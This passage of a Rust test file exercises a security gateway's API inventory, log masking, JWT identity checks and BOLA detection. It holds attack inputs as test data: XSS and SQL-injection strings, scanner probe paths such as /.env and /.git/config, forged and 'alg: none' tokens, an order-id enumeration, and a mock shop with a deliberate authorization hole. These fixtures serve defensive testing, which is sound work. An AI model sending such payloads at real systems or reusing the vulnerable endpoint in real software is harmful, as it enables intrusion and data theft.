        (inv["confirmed"].as_u64(), inv["probation"].as_u64()),
        (Some(3), Some(0))
    );
    let carts = inventory_route(&inv, "POST /api/v2/carts");
    assert_eq!(carts["auth"]["schemes"][0], "bearer");
    assert_eq!(carts["stats"]["served"], 3);
    assert_eq!(inv["spec"]["operations"], 2);
    assert_eq!(inv["spec"]["used"], 1);
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_api_alerts_total{kind=\"shadow\"} 2"),
        "{m}"
    );
    assert!(
        m.contains("pattern_guard_api_alerts_total{kind=\"change\"} 1"),
        "{m}"
    );
    assert!(m.contains("pattern_guard_api_routes 3"), "{m}");

    // the draft lists the routes the application served
    let draft = send(gw.admin, "GET", "/inventory/openapi.json", &[], "").await;
    assert_eq!(draft.headers["content-type"], "application/json");
    let d: serde_json::Value = serde_json::from_str(&draft.body).unwrap();
    assert_eq!(d["openapi"], "3.0.3");
    let paths = d["paths"].as_object().unwrap();
    let listed: Vec<&str> = paths.keys().map(String::as_str).collect();
    assert_eq!(
        listed,
        ["/api/internal/export", "/api/orders/{n}", "/api/v2/carts"]
    );
    let post = &paths["/api/v2/carts"]["post"];
    let body = &post["requestBody"]["content"]["application/json"]["schema"]["properties"];
    assert_eq!(body["qty"]["type"], "integer");
    assert_eq!(post["security"][0]["bearer"], serde_json::json!([]));
    assert_eq!(
        paths["/api/orders/{n}"]["get"]["x-pattern-guard"]["documented"],
        true
    );

    // a reload reads the spec again: the shadow route is documented now
    std::fs::write(
        &spec,
        "openapi: 3.0.3\ninfo: {title: shop, version: '2'}\npaths:\n  /api/internal/export:\n    get: {}\n",
    )
    .unwrap();
    let cfg = gw.state.compiled().cfg.clone();
    pattern_guard_gateway::reload(&gw.state, cfg).unwrap();
    let inv: serde_json::Value =
        serde_json::from_str(&send(gw.admin, "GET", "/inventory", &[], "").await.body).unwrap();
    let export = inventory_route(&inv, "GET /api/internal/export");
    assert_eq!(export["spec"]["status"], "documented");
    // an unreadable spec is refused like any other config error
    std::fs::write(&spec, "openapi: [").unwrap();
    let cfg = gw.state.compiled().cfg.clone();
    let e = pattern_guard_gateway::reload(&gw.state, cfg).unwrap_err();
    assert!(e.contains("api.spec"), "{e}");
    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn sensitive_responses_label_routes_and_the_log_is_masked() {
    use pattern_guard_gateway::hardening::classify::Class;
    // streamed (no response inspection) and buffered (response inspection on)
    for (name, extra) in [
        ("classify-streamed", "[api]\nclassify_one_in = 1\n"),
        (
            "classify-buffered",
            "[api]\nclassify_one_in = 1\n[response_inspection]\nenabled = true\naction = \"log\"\n",
        ),
    ] {
        let dir = test_dir(name);
        let (gw, log) = start_api_gateway(&dir, extra).await;
        let client = ("x-forwarded-for", "198.51.100.30");
        let r = send(gw.addr, "GET", "/api/cards/7", &[client], "").await;
        assert_eq!(r.status, StatusCode::OK, "{name}");
        assert!(
            r.body.contains("4111 1111 1111 1111"),
            "the response itself is untouched"
        );
        // two more clients confirm the route, so the draft lists it
        for ip in ["198.51.100.31", "198.51.100.32"] {
            send(
                gw.addr,
                "GET",
                "/api/cards/8",
                &[("x-forwarded-for", ip)],
                "",
            )
            .await;
        }
        send(gw.addr, "GET", "/api/orders/5", &[client], "").await;
        let inv = &gw.state.learned.inventory;
        wait_for("the card label", || {
            inv.sensitivity("GET /api/cards/{n}") == Some(Class::Card)
        })
        .await;
        let c = gw.state.compiled();
        assert_eq!(
            inv.sensitivity_of("GET", "/api/cards/9?x=1", c.api_spec.as_deref()),
            Some(Class::Card)
        );
        // an order number that passes Luhn and a request UUID are not sensitive
        let doc = || -> serde_json::Value {
            let routes = inv.snapshot();
            let r = routes.iter().find(|(k, _)| k == "GET /api/orders/{n}");
            serde_json::json!(r.map(|(_, r)| (r.responses_classified, r.data_classes)))
        };
        wait_for("the orders response classified", || doc()[0] == 1).await;
        assert_eq!(doc()[1], 0, "{name}");
        assert_eq!(inv.sensitivity("GET /api/orders/{n}"), None);
        let classified = || {
            inv.snapshot()
                .iter()
                .find(|(k, _)| k == "GET /api/cards/{n}")
                .map_or(0, |(_, r)| r.responses_classified)
        };
        wait_for("the three card responses classified", || classified() == 3).await;

        let v: serde_json::Value =
            serde_json::from_str(&send(gw.admin, "GET", "/inventory", &[], "").await.body).unwrap();
        let cards = inventory_route(&v, "GET /api/cards/{n}");
        assert_eq!(cards["data"]["sensitivity"], "card");
        assert_eq!(cards["data"]["classified"], 3);
        assert!(inventory_route(&v, "GET /api/orders/{n}")["data"]["sensitivity"].is_null());
        let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
        assert!(
            m.contains("pattern_guard_responses_classified_total 4"),
            "{m}"
        );
        assert!(
            m.contains("pattern_guard_sensitive_responses_total{class=\"card\"} 3"),
            "{m}"
        );
        let draft = send(gw.admin, "GET", "/inventory/openapi.json", &[], "")
            .await
            .body;
        let d: serde_json::Value = serde_json::from_str(&draft).unwrap();
        assert_eq!(
            d["paths"]["/api/cards/{n}"]["get"]["x-pattern-guard"]["data"]["sensitivity"],
            "card"
        );

        // a logged request: the card number in its query is masked, the attack is not
        let r = send(
            gw.addr,
            "GET",
            "/api/search?card=4111111111111111&q=%3Cscript%3Ealert(1)%3C/script%3E",
            &[client],
            "",
        )
        .await;
        assert_eq!(r.status, StatusCode::OK, "detect mode");
        let is_search = |v: &serde_json::Value| {
            v["http"]["url"]
                .as_str()
                .is_some_and(|u| u.starts_with("/api/search"))
        };
        let lines = log_lines_where(&log, 1, is_search).await;
        let line = lines.iter().find(|v| is_search(v)).unwrap();
        assert_eq!(
            line["http"]["url"],
            "/api/search?card=4111********1111&q=%3Cscript%3Ealert(1)%3C/script%3E"
        );
        assert_eq!(line["pattern_guard"]["waf"][0]["location"], "query:q");
        assert!(
            !std::fs::read_to_string(&log)
                .unwrap()
                .contains("4111111111111111"),
            "no raw card number anywhere in the log"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }
}

/// `n` letters for `i` (`0` → `a`, `27` → `bb`…), for paths without digits (a digit would be
/// templated away and make every probe the same route).
fn letters(mut i: usize) -> String {
    let mut s = String::new();
    loop {
        s.push((b'a' + (i % 26) as u8) as char);
        i /= 26;
        if i == 0 {
            return s;
        }
    }
}

#[tokio::test]
async fn scanner_probes_against_a_catch_all_app_are_no_shadow_apis() {
    let dir = test_dir("scanner");
    let spec = dir.join("openapi.yaml");
    std::fs::write(
        &spec,
        "openapi: 3.0.3\ninfo: {title: shop, version: '1'}\npaths:\n  /api/orders/{id}:\n    get:\n      parameters:\n        - {name: id, in: path, required: true, schema: {type: integer}}\n  /api/legacy:\n    get: {}\n  /api/webhook:\n    post: {}\n",
    )
    .unwrap();
    let extra = format!(
        "[access]\nallow = [\"198.51.100.99\"]\n[api]\nspec = {:?}\n",
        spec.display().to_string()
    );
    let (gw, log) = start_api_gateway(&dir, &extra).await;
    let scanners = ["203.0.113.66", "203.0.113.67", "203.0.113.68"];
    let xff = |ip: &'static str| ("x-forwarded-for", ip);
    // one scanner, hundreds of clean-looking probes, every one answered 200 (detect mode)
    for i in 0..300 {
        let path = format!("/{}-{}", letters(i), letters(i * 7 + 3));
        let r = send(gw.addr, "GET", &path, &[xff(scanners[0])], "").await;
        assert_eq!(r.status, StatusCode::OK, "the app answers everything");
    }
    for ip in scanners {
        // well-known probes, attacks, and paths the app refuses before routing: never
        // evidence, from however many clients
        for path in [
            "/.env",
            "/wp-login.php",
            "/.git/config",
            "/phpmyadmin/index.php",
            "/backup-site?q=%3Cscript%3Ealert(1)%3C/script%3E",
            "/api/legacy?id=1%27%20OR%20%271%27=%271",
            "/auth-first/admin",
            "/auth-first/settings",
        ] {
            send(gw.addr, "GET", path, &[xff(ip)], "").await;
        }
        // CORS preflights are answered for any path: no use of the operations they name,
        // also from the allow list
        for who in [ip, "198.51.100.99"] {
            for path in ["/api/legacy", "/api/orders/1"] {
                let r = send(gw.addr, "OPTIONS", path, &[xff(who)], "").await;
                assert_eq!(r.status, StatusCode::OK);
            }
        }
    }
    // attack traffic and preflights didn't mark the documented operations as used
    let inv: serde_json::Value =
        serde_json::from_str(&send(gw.admin, "GET", "/inventory", &[], "").await.body).unwrap();
    assert_eq!(inv["spec"]["used"], 0, "{}", inv["spec"]);
    assert_eq!(inv["confirmed"], 0, "{inv}");
    assert!(inv["probation"].as_u64().unwrap() >= 300);
    // an allow-listed partner calling a documented webhook marks it as used
    let partner = send(
        gw.addr,
        "POST",
        "/api/webhook",
        &[xff("198.51.100.99")],
        "{}",
    )
    .await;
    assert_eq!(partner.status, StatusCode::OK);
    // a real undocumented route used by three ordinary clients is a shadow API
    for ip in ["198.51.100.40", "198.51.100.41", "198.51.100.42"] {
        let r = send(gw.addr, "GET", "/api/reports", &[xff(ip)], "").await;
        assert_eq!(r.status, StatusCode::OK);
    }
    let is_api = |v: &serde_json::Value| v["event_type"] == "api";
    let lines = log_lines_where(&log, 1, is_api).await;
    let api: Vec<&serde_json::Value> = lines.iter().filter(|v| is_api(v)).collect();
    assert_eq!(api.len(), 1, "only the real route: {api:?}");
    assert_eq!(api[0]["pattern_guard"]["api"]["route"], "GET /api/reports");
    let inv: serde_json::Value =
        serde_json::from_str(&send(gw.admin, "GET", "/inventory", &[], "").await.body).unwrap();
    assert_eq!(inv["spec"]["used"], 1, "the webhook: {}", inv["spec"]);
    assert_eq!(inv["confirmed"], 1);
    let has = |route: &str| {
        inv["routes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|r| r["route"] == route)
    };
    assert!(!has("GET /.env"), "a scanner probe is no evidence");
    assert!(
        !has("POST /api/webhook"),
        "trusted requests are no evidence about routes"
    );
    let d: serde_json::Value = serde_json::from_str(
        &send(gw.admin, "GET", "/inventory/openapi.json", &[], "")
            .await
            .body,
    )
    .unwrap();
    let listed: Vec<&str> = d["paths"]
        .as_object()
        .unwrap()
        .keys()
        .map(String::as_str)
        .collect();
    assert_eq!(listed, ["/api/reports"], "no draft operation for a probe");
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_api_alerts_total{kind=\"shadow\"} 1"),
        "{m}"
    );
    assert!(m.contains("pattern_guard_api_routes 1"), "{m}");
    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn junk_routes_cannot_fill_the_inventory() {
    use pattern_guard_gateway::hardening::classify::Class;
    use pattern_guard_gateway::observability::inventory::MAX_PROBATION;
    let dir = test_dir("junk-routes");
    let up = start_api_upstream().await;
    let state = dir.join("state.json");
    let spec = dir.join("openapi.json");
    std::fs::write(&spec, r#"{"openapi": "3.0.3", "paths": {}}"#).unwrap();
    let log = dir.join("decisions.jsonl");
    let toml = format!(
        "upstream = \"http://{up}\"\nmode = \"detect\"\n[api]\nspec = {:?}\nclassify_one_in = 1\n[persistence]\npath = {:?}\ninterval_secs = 0\n[log]\ndecisions = {:?}\n[client_ip]\ntrusted_proxies = [\"127.0.0.1\"]\n",
        spec.display().to_string(),
        state.display().to_string(),
        log.display().to_string()
    );
    let cfg = GatewayConfig::from_toml_str(&toml).unwrap();
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    let al = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let admin = al.local_addr().unwrap();
    let (stop, stopped) = tokio::sync::oneshot::channel::<()>();
    let server = tokio::spawn(pattern_guard_gateway::run_until(
        cfg,
        None,
        l,
        Some(al),
        async {
            let _ = stopped.await;
        },
    ));
    wait_for_listener(addr).await;

    // a scanner: more distinct paths than probation holds, every one a 404
    let client = Client::builder(TokioExecutor::new()).build_http::<Full<Bytes>>();
    let junk = MAX_PROBATION + 100;
    let mut tasks = tokio::task::JoinSet::new();
    for w in 0..32usize {
        let client = client.clone();
        tasks.spawn(async move {
            for i in (w..junk).step_by(32) {
                let req = Request::get(format!("http://{addr}/missing/{}", letters(i)))
                    .header("x-forwarded-for", "203.0.113.70")
                    .body(Full::new(Bytes::new()))
                    .unwrap();
                let resp = client.request(req).await.unwrap();
                assert_eq!(resp.status(), StatusCode::NOT_FOUND);
                let _ = resp.into_body().collect().await;
            }
        });
    }
    while let Some(r) = tasks.join_next().await {
        r.unwrap();
    }
    let inv: serde_json::Value =
        serde_json::from_str(&send(admin, "GET", "/inventory", &[], "").await.body).unwrap();
    assert_eq!(inv["confirmed"], 0);
    assert_eq!(
        inv["probation"].as_u64(),
        Some(0),
        "404s add no route, so they can't push a waiting one out"
    );

    // a new real route still gets confirmed, alerted on and labelled
    for ip in ["198.51.100.50", "198.51.100.51", "198.51.100.52"] {
        let r = send(addr, "GET", "/api/cards/7", &[("x-forwarded-for", ip)], "").await;
        assert_eq!(r.status, StatusCode::OK);
    }
    let lines = log_lines_where(&log, 1, |v| v["event_type"] == "api").await;
    let shadow = lines.iter().find(|v| v["event_type"] == "api").unwrap();
    assert_eq!(
        shadow["pattern_guard"]["api"]["route"],
        "GET /api/cards/{n}"
    );
    for _ in 0..300 {
        let inv: serde_json::Value =
            serde_json::from_str(&send(admin, "GET", "/inventory", &[], "").await.body).unwrap();
        if inventory_route(&inv, "GET /api/cards/{n}")["data"]["sensitivity"]
            == Class::Card.as_str()
        {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let inv: serde_json::Value =
        serde_json::from_str(&send(admin, "GET", "/inventory", &[], "").await.body).unwrap();
    let cards = inventory_route(&inv, "GET /api/cards/{n}");
    assert_eq!(cards["confirmed"], true);
    assert_eq!(cards["data"]["sensitivity"], "card");

    // only the confirmed route is persisted
    stop.send(()).unwrap();
    tokio::time::timeout(Duration::from_secs(10), server)
        .await
        .expect("graceful shutdown")
        .unwrap()
        .unwrap();
    let saved: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(dir.join("state.json.inventory")).unwrap())
            .unwrap();
    let routes: Vec<&str> = saved["routes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|r| r["route"].as_str().unwrap())
        .collect();
    assert_eq!(routes, ["GET /api/cards/{n}"]);
    let _ = std::fs::remove_dir_all(&dir);
}

/// Waits until `addr` accepts connections.
async fn wait_for_listener(addr: SocketAddr) {
    for _ in 0..500 {
        if tokio::net::TcpStream::connect(addr).await.is_ok() {
            return;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    panic!("{addr} never accepted");
}

#[tokio::test]
async fn masking_keeps_the_url_structure_and_accounts_are_labelled() {
    use pattern_guard_gateway::hardening::classify::Class;
    let dir = test_dir("mask-structure");
    let (gw, log) = start_api_gateway(&dir, "[api]\nclassify_one_in = 1\n").await;
    let client = ("x-forwarded-for", "198.51.100.60");
    // an IBAN in the path, a card under an account name, an encoded `&`, `=`, `#` and `/`
    // in a value with an e-mail address, and an attack so the request is logged
    let target = "/api/accounts/DE89370400440532013000/balance?account_number=4111111111111111&q=x%26role%3Dadmin%23top%2Fa%20jane@example.com&x=%3Cscript%3Ealert(1)%3C/script%3E";
    let r = send(gw.addr, "GET", target, &[client], "").await;
    assert_eq!(r.status, StatusCode::OK, "detect mode");
    let is_accounts = |v: &serde_json::Value| {
        v["http"]["url"]
            .as_str()
            .is_some_and(|u| u.starts_with("/api/accounts/"))
    };
    let lines = log_lines_where(&log, 1, is_accounts).await;
    let line = lines.iter().find(|v| is_accounts(v)).unwrap();
    let url = line["http"]["url"].as_str().unwrap();
    assert_eq!(
        url,
        "/api/accounts/DE89**************3000/balance?account_number=4111********1111&q=x%26role%3Dadmin%23top%2Fa+j***@example.com&x=%3Cscript%3Ealert(1)%3C/script%3E"
    );
    // the logged URL has the parameters and segments the client sent, no more
    let params: Vec<&str> = url
        .split_once('?')
        .unwrap()
        .1
        .split('&')
        .map(|p| p.split('=').next().unwrap())
        .collect();
    assert_eq!(params, ["account_number", "q", "x"]);
    assert!(!url.contains('#'));
    assert_eq!(url.split('?').next().unwrap().matches('/').count(), 4);
    let all = std::fs::read_to_string(&log).unwrap();
    for raw in [
        "DE89370400440532013000",
        "4111111111111111",
        "jane@example.com",
    ] {
        assert!(!all.contains(raw), "{raw} in the log");
    }
    // the response is labelled: a card under `primaryAccountNumber`, an IBAN under
    // `bank_account`. The attack is no evidence, so its label waits until a clean request
    // adds the route.
    let r = send(
        gw.addr,
        "GET",
        "/api/accounts/DE89370400440532013000/balance",
        &[client],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK);
    let inv = &gw.state.learned.inventory;
    let c = gw.state.compiled();
    let spec = c.api_spec.as_deref();
    wait_for("the account labels", || {
        inv.sensitivity_of("GET", "/api/accounts/DE89370400440532013000/balance", spec)
            == Some(Class::Card)
    })
    .await;
    let route = inv.route_of("GET", "/api/accounts/DE89370400440532013000/balance", spec);
    assert_eq!(route, "GET /api/accounts/{hex}/balance");
    let (_, r) = inv
        .snapshot()
        .into_iter()
        .find(|(k, _)| *k == route)
        .unwrap();
    assert_eq!(Class::in_bits(r.data_classes), [Class::Iban, Class::Card]);
    let _ = std::fs::remove_dir_all(&dir);
}

// ---- verified identity ([identity]) ----

const JWT_SECRET: &str = "e2e-secret-e2e-secret-e2e-secret-0001";

/// An HS256 token for `sub`, valid for an hour, signed with `secret`.
fn jwt(sub: &str, secret: &str) -> String {
    use hmac::{Hmac, Mac};
    use pattern_guard_gateway::identity::jwt::b64url_encode;
    let exp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs()
        + 3600;
    let msg = format!(
        "{}.{}",
        b64url_encode(br#"{"alg":"HS256","typ":"JWT"}"#),
        b64url_encode(format!(r#"{{"sub":"{sub}","exp":{exp}}}"#).as_bytes())
    );
    let mut mac = Hmac::<Sha256>::new_from_slice(secret.as_bytes()).unwrap();
    mac.update(msg.as_bytes());
    format!("{msg}.{}", b64url_encode(&mac.finalize().into_bytes()))
}

/// The decision-log lines once `n` are there (or after 2 s).
#[tokio::test]
async fn verified_tokens_name_the_user_and_others_name_nobody() {
    let dir = std::env::temp_dir().join(format!("pg_gw_identity_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let log = dir.join("decisions.jsonl");
    let _ = std::fs::remove_file(&log);
    let gw = start_gateway(&format!(
        "mode = \"detect\"\n[identity]\nhs256_secret = \"{JWT_SECRET}\"\n[log]\ndecisions = \"{}\"\ninclude_allowed = true",
        log.display()
    ))
    .await;
    let good = jwt("alice", JWT_SECRET);
    let forged = jwt("alice", "another-secret-another-secret-0002");
    let none = format!(
        "{}.{}.",
        pattern_guard_gateway::identity::jwt::b64url_encode(br#"{"alg":"none"}"#),
        good.split('.').nth(1).unwrap()
    );
    for t in [&good, &forged, &none, &good] {
        let auth = format!("Bearer {t}");
        let r = send(gw.addr, "GET", "/account", &[("authorization", &auth)], "").await;
        assert_eq!(r.status, StatusCode::OK, "identity never blocks");
    }
    let lines = log_lines(&log, 4).await;
    let users: Vec<Option<&str>> = lines
        .iter()
        .map(|l| l["pattern_guard"]["user"].as_str())
        .collect();
    assert_eq!(users.len(), 4);
    let alice = users[0].expect("a verified token names the user");
    assert_eq!(alice.len(), 16, "a 64-bit hash");
    assert_eq!(users, [Some(alice), None, None, Some(alice)]);
    let text = std::fs::read_to_string(&log).unwrap();
    assert!(
        !text.contains("alice") && !text.contains(&good[..20]),
        "never raw"
    );
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_identity_tokens_total{result=\"verified\"} 2"),
        "{m}"
    );
    assert!(
        m.contains("pattern_guard_identity_tokens_total{result=\"invalid\"} 2"),
        "{m}"
    );
    let _ = std::fs::remove_dir_all(&dir);
}

// ---- BOLA ([bola]) ----

/// A shop API with a BOLA: `GET /api/orders?owner=NAME` lists the five orders of alice
/// (100–104), bob (200–204) or anyone else (300–304), and carol's sixty (400–459);
/// `/api/orders/{id}` serves any order from 100 to 499 (and created ones) to any method
/// without checking whose it is, and 404s the rest; `POST /api/orders` creates one (201
/// with `Location`); `GET /api/products` is a catalog of 2 000 products (ids 1–2000).
async fn start_shop() -> SocketAddr {
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    let next = Arc::new(std::sync::atomic::AtomicU64::new(900));
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            let next = next.clone();
            tokio::spawn(async move {
                let svc = service_fn(move |req: Request<hyper::body::Incoming>| {
                    let next = next.clone();
                    async move {
                        let path = req.uri().path().to_string();
                        let query = req.uri().query().unwrap_or("").to_string();
                        let order = |id: u64| format!("{{\"id\":{id},\"total\":\"9.50\"}}");
                        let mut location = None;
                        let (status, body) = if path == "/api/products" {
                            let items: Vec<String> = (1..=2000)
                                .map(|i| format!("{{\"id\":{i},\"price\":\"1.00\"}}"))
                                .collect();
                            (200, format!("{{\"products\":[{}]}}", items.join(",")))
                        } else if path == "/api/orders" {
                            if req.method() == hyper::Method::POST {
                                let id = next.fetch_add(1, Ordering::SeqCst);
                                location = Some(format!("/api/orders/{id}"));
                                (201, order(id))
                            } else {
                                let (first, n) = match query.strip_prefix("owner=") {
                                    Some("alice") => (100, 5),
                                    Some("bob") => (200, 5),
                                    Some("carol") => (400, 60),
                                    _ => (300, 5),
                                };
                                let items: Vec<String> = (first..first + n).map(order).collect();
                                (200, format!("{{\"orders\":[{}]}}", items.join(",")))
                            }
                        } else {
                            let id = (path.strip_prefix("/api/orders/"))
                                .and_then(|i| i.parse::<u64>().ok())
                                .filter(|i| (100..500).contains(i) || (900..1000).contains(i));
                            match id {
                                Some(id) => (200, order(id)),
                                None => (404, "{\"error\":\"not found\"}".to_string()),
                            }
                        };
                        let mut r = Response::new(Full::new(Bytes::from(body)));
                        *r.status_mut() = StatusCode::from_u16(status).unwrap();
                        r.headers_mut()
                            .insert("content-type", "application/json".parse().unwrap());
                        if let Some(l) = location {
                            r.headers_mut().insert("location", l.parse().unwrap());
                        }
                        Ok::<_, Infallible>(r)
                    }
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .await;
            });
        }
    });
    addr
}

/// `[identity]` and `[bola]` for the shop's orders, plus `extra`, logging every decision
/// to `log`.
fn bola_config(shop: SocketAddr, log: &std::path::Path, extra: &str) -> String {
    format!(
        "upstream = \"http://{shop}\"\n{extra}\n[identity]\nhs256_secret = \"{JWT_SECRET}\"\n[[bola.endpoints]]\npath = \"/api/orders/{{id}}\"\nname = \"orders\"\n[log]\ndecisions = {:?}\ninclude_allowed = true\n",
        log.display().to_string()
    )
}

async fn start_gateway_toml(toml: &str) -> Gw {
    let cfg = GatewayConfig::from_toml_str(toml).unwrap();
    let state = pattern_guard_gateway::build_state(cfg).unwrap();
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    let al = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let admin = al.local_addr().unwrap();
    pattern_guard_gateway::start_background(&state, Some(al)).unwrap();
    tokio::spawn(pattern_guard_gateway::serve(state.clone(), l));
    Gw { addr, admin, state }
}

/// `GET path` as `user` (a verified token); the status.
async fn as_user(addr: SocketAddr, user: &str, method: &str, path: &str) -> StatusCode {
    let auth = format!("Bearer {}", jwt(user, JWT_SECRET));
    send(addr, method, path, &[("authorization", &auth)], "")
        .await
        .status
}

/// `method path` with `body` (of `content_type`) as `user`; the status.
async fn as_user_with(
    addr: SocketAddr,
    user: &str,
    method: &str,
    path: &str,
    content_type: &str,
    body: &str,
) -> StatusCode {
    let auth = format!("Bearer {}", jwt(user, JWT_SECRET));
    let headers = [
        ("authorization", auth.as_str()),
        ("content-type", content_type),
    ];
    send(addr, method, path, &headers, body).await.status
}

/// `(user hash, path, pattern_guard.bola)` of each decision-log line.
fn bola_lines(lines: &[serde_json::Value]) -> Vec<(String, String, serde_json::Value)> {
    lines
        .iter()
        .map(|l| {
            (
                l["pattern_guard"]["user"]
                    .as_str()
                    .unwrap_or("")
                    .to_string(),
                l["http"]["url"].as_str().unwrap_or("").to_string(),
                l["pattern_guard"]["bola"].clone(),
            )
        })
        .collect()
}

#[tokio::test]
async fn bola_flags_an_enumerating_user_and_not_normal_users() {
    let shop = start_shop().await;
    let dir = std::env::temp_dir().join(format!("pg_gw_bola_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let log = dir.join("detect.jsonl");
    let _ = std::fs::remove_file(&log);
    // every client here is 127.0.0.1, which the engine would see as one actor walking ids
    // (and whose lists, blocked, would teach nothing): it trusts the address, so this is
    // about `[bola]` alone
    let guard = dir.join("guard.toml");
    std::fs::write(&guard, "[guard.actors.\"ip:127.0.0.1\"]\ntrusted = true\n").unwrap();
    let extra = format!(
        "mode = \"detect\"\nguard_config = {:?}",
        guard.display().to_string()
    );
    let gw = start_gateway_toml(&bola_config(shop, &log, &extra)).await;
    let a = gw.addr;
    let ok = StatusCode::OK;

    // customers list their orders, open them (again), create one and open it
    for (user, first) in [("alice", 100), ("bob", 200)] {
        assert_eq!(
            as_user(a, user, "GET", &format!("/api/orders?owner={user}")).await,
            ok
        );
        for round in 0..2 {
            for id in first..first + 5 {
                assert_eq!(
                    as_user(a, user, "GET", &format!("/api/orders/{id}")).await,
                    ok
                );
            }
            if round == 0 {
                let created = as_user(a, user, "POST", "/api/orders").await;
                assert_eq!(created, StatusCode::CREATED);
            }
        }
    }
    assert_eq!(as_user(a, "alice", "GET", "/api/orders/900").await, ok);
    assert_eq!(as_user(a, "bob", "GET", "/api/orders/901").await, ok);
    // mallory lists hers, opens one, then walks through alice's and on
    assert_eq!(
        as_user(a, "mallory", "GET", "/api/orders?owner=mallory").await,
        ok
    );
    assert_eq!(as_user(a, "mallory", "GET", "/api/orders/300").await, ok);
    for id in 100..108 {
        let s = as_user(a, "mallory", "GET", &format!("/api/orders/{id}")).await;
        assert_eq!(s, ok, "detect mode: nothing is enforced");
    }
    // ... and names another order next to her own
    assert_eq!(
        as_user(a, "mallory", "GET", "/api/orders/301?id=102").await,
        ok
    );

    let n = 2 * (1 + 10 + 1 + 1) + 2 + 8 + 1;
    let lines = log_lines(&log, n).await;
    assert_eq!(lines.len(), n);
    let lines = bola_lines(&lines);
    let mallory = lines[n - 11].0.clone();
    assert_eq!(lines[n - 11].1, "/api/orders?owner=mallory");
    let flagged: Vec<_> = lines.iter().filter(|l| !l.2.is_null()).collect();
    assert!(
        flagged.iter().all(|l| l.0 == mallory),
        "only mallory: {flagged:?}"
    );
    let urls: Vec<&str> = flagged.iter().map(|l| l.1.as_str()).collect();
    assert_eq!(
        urls,
        [
            "/api/orders/104",
            "/api/orders/105",
            "/api/orders/106",
            "/api/orders/107",
            "/api/orders/301?id=102"
        ],
        "the fifth foreign order on"
    );
    let first = &flagged[0].2;
    assert_eq!(
        first["signals"],
        serde_json::json!(["unowned", "sequential"])
    );
    assert_eq!(first["endpoint"], "orders");
    assert_eq!(first["action"], "log");
    assert_eq!(first["unowned"], serde_json::json!([5, 5]));
    assert_eq!(first["object"].as_str().unwrap().len(), 16, "a hash");
    assert_eq!(flagged[4].2["signals"], serde_json::json!(["pollution"]));
    let text = std::fs::read_to_string(&log).unwrap();
    for l in text.lines() {
        let pg = serde_json::from_str::<serde_json::Value>(l).unwrap()["pattern_guard"].to_string();
        assert!(
            !pg.contains("mallory") && !pg.contains("alice"),
            "no raw user: {pg}"
        );
    }
    let line: serde_json::Value = text
        .lines()
        .map(|l| serde_json::from_str::<serde_json::Value>(l).unwrap())
        .find(|l| l["pattern_guard"]["bola"].is_object())
        .unwrap();
    assert_eq!(line["http"]["url"], "/api/orders/104");
    assert_eq!(line["event_type"], "alert");
    // (the behavioural engine may want this walk challenged; a log-only signal never
    // takes the attribution)
    assert_ne!(line["pattern_guard"]["layer"], "bola");
    assert!(
        line["pattern_guard"]["reasons"]
            .to_string()
            .contains("bola:orders:unowned+sequential user="),
        "{line}"
    );
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    for want in [
        "pattern_guard_bola_flagged_requests_total 5",
        "pattern_guard_bola_signals_total{signal=\"unowned\"} 4",
        "pattern_guard_bola_signals_total{signal=\"sequential\"} 4",
        "pattern_guard_bola_signals_total{signal=\"pollution\"} 1",
        "pattern_guard_bola_users 3",
    ] {
        assert!(m.contains(want), "{want}\n{m}");
    }

    // prevent mode with action = "block" (and a threshold of 2): her second foreign
    // order is refused; her own orders, and everyone else's own, are still served
    let log = dir.join("prevent.jsonl");
    let _ = std::fs::remove_file(&log);
    let toml = bola_config(shop, &log, "mode = \"prevent\"").replace(
        "[[bola.endpoints]]",
        "[bola]\naction = \"block\"\nunowned = 2\n[[bola.endpoints]]",
    );
    let gw = start_gateway_toml(&toml).await;
    let a = gw.addr;
    assert_eq!(
        as_user(a, "alice", "GET", "/api/orders?owner=alice").await,
        ok
    );
    assert_eq!(
        as_user(a, "mallory", "GET", "/api/orders?owner=mallory").await,
        ok
    );
    assert_eq!(as_user(a, "mallory", "GET", "/api/orders/100").await, ok);
    let blocked = as_user(a, "mallory", "GET", "/api/orders/150").await;
    assert_eq!(blocked, StatusCode::FORBIDDEN);
    assert_eq!(
        as_user(a, "mallory", "GET", "/api/orders/302").await,
        ok,
        "hers"
    );
    assert_eq!(
        as_user(a, "alice", "GET", "/api/orders/104").await,
        ok,
        "alice's"
    );
    let lines = log_lines(&log, 6).await;
    let line = lines
        .iter()
        .find(|l| l["http"]["status"] == 403)
        .expect("the block is logged");
    assert_eq!(line["http"]["url"], "/api/orders/150");
    assert_eq!(line["pattern_guard"]["layer"], "bola");
    assert_eq!(line["pattern_guard"]["action"], "block");
    let m = send(gw.admin, "GET", "/metrics", &[], "").await.body;
    assert!(
        m.contains("pattern_guard_blocked_total{layer=\"bola\"} 1"),
        "{m}"
    );
    let _ = std::fs::remove_dir_all(&dir);
